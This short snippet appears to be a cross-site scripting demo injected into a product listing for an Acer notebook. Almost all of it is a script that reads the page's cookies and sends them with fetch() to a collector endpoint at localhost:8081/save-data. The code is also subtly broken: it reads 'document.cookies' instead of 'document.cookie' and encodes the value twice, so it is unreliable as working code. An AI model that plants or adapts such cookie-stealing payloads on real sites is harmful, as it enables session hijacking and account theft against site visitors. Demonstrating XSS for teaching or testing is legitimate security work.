```html
<!-- xss script demo -->
<script>
'use strict'
const url = new URL('http://localhost:8081/save-data');
url.searchParams.set('cookies', encodeURIComponent(document.cookies));
fetch(url.toString());
</script>
```

Price: 2699.99

Name: Notebook ACER 16GB i7 11a gen ssd 512gb
